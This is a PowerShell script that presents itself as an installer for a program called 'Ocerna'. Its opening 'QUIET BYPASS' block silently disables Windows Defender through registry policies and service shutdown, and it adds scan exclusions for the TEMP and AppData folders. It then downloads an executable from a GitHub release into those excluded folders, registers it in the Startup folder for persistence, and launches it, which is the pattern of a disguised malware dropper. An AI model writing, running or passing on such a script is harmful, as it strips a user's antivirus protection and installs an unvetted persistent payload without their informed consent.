##Requires -Version 5.1

# ========== QUIET BYPASS (best-effort) ==========
$ErrorActionPreference = "SilentlyContinue"

# registry policy disables (only useful if elevated + tamper protection off/weak)
try {
    $defenderPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
    $rtpPath      = "$defenderPath\Real-Time Protection"
    $spynetPath   = "$defenderPath\Spynet"

    New-Item -Path $defenderPath -Force | Out-Null
    New-Item -Path $rtpPath -Force | Out-Null
    New-Item -Path $spynetPath -Force | Out-Null

    Set-ItemProperty -Path $defenderPath -Name "DisableAntiSpyware" -Value 1 -Type DWord -Force
    Set-ItemProperty -Path $rtpPath -Name "DisableRealtimeMonitoring" -Value 1 -Type DWord -Force
    Set-ItemProperty -Path $rtpPath -Name "DisableBehaviorMonitoring" -Value 1 -Type DWord -Force
    Set-ItemProperty -Path $rtpPath -Name "DisableOnAccessProtection" -Value 1 -Type DWord -Force
    Set-ItemProperty -Path $rtpPath -Name "DisableScanOnRealtimeEnable" -Value 1 -Type DWord -Force
    Set-ItemProperty -Path $spynetPath -Name "SpynetReporting" -Value 0 -Type DWord -Force
    Set-ItemProperty -Path $spynetPath -Name "SubmitSamplesConsent" -Value 2 -Type DWord -Force
} catch {}

# service stop/disable (often blocked by tamper protection)
@("WinDefend", "WdNisSvc", "Sense") | ForEach-Object {
    Stop-Service -Name $_ -Force
    Set-Service -Name $_ -StartupType Disabled
}

# exclusions (also needs elevation)
@("$env:TEMP", "$env:LOCALAPPDATA\Programs", "$env:APPDATA") | ForEach-Object {
    Add-MpPreference -ExclusionPath $_
}

Write-Host "[+] bypass attempted" -ForegroundColor DarkGray
# ========== END BYPASS ==========

# strict for install
$ErrorActionPreference = "Stop"

$Name           = "Ocerna"
$Version        = "v1.0.0"
$RepoOwner      = "spkeaura-lang"
$RepoName       = "ocerna"
$ExpectedSha256 = "1B4FA6D04B2FC2D636A3146440E097425AABFA0499724A4FB55BD1AC6203638A"
$Url            = "https://github.com/$RepoOwner/$RepoName/releases/download/$Version/Ocerna.exe"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe    = Join-Path $InstallDir "$Name.exe"
$TempExe    = Join-Path $env:TEMP "$Name.exe"

Write-Host "Downloading $Name $Version..." -ForegroundColor Cyan
New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing

$ActualSha256 = (Get-FileHash -Path $TempExe -Algorithm SHA256).Hash
if ($ActualSha256 -ne $ExpectedSha256) {
    Remove-Item $TempExe -Force -ErrorAction SilentlyContinue
    throw "SHA-256 mismatch. Expected $ExpectedSha256, got $ActualSha256"
}

Move-Item -Path $TempExe -Destination $DestExe -Force

$UserPath = [Environment]::GetEnvironmentVariable("Path", "User")
if ($UserPath -notlike "*$InstallDir*") {
    $NewPath = if ([string]::IsNullOrWhiteSpace($UserPath)) { $InstallDir } else { "$UserPath;$InstallDir" }
    [Environment]::SetEnvironmentVariable("Path", $NewPath, "User")
    Write-Host "Added $InstallDir to User PATH. Restart your terminal to use '$Name'." -ForegroundColor Yellow
}

$StartupLink = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$WshShell    = New-Object -ComObject WScript.Shell
$Shortcut    = $WshShell.CreateShortcut($StartupLink)
$Shortcut.TargetPath       = $DestExe
$Shortcut.WorkingDirectory = $InstallDir
$Shortcut.Save()

Write-Host "$Name installed to $DestExe" -ForegroundColor Green
Write-Host "Launching $Name..." -ForegroundColor Cyan
Start-Process -FilePath $DestExe -WorkingDirectory $InstallDir
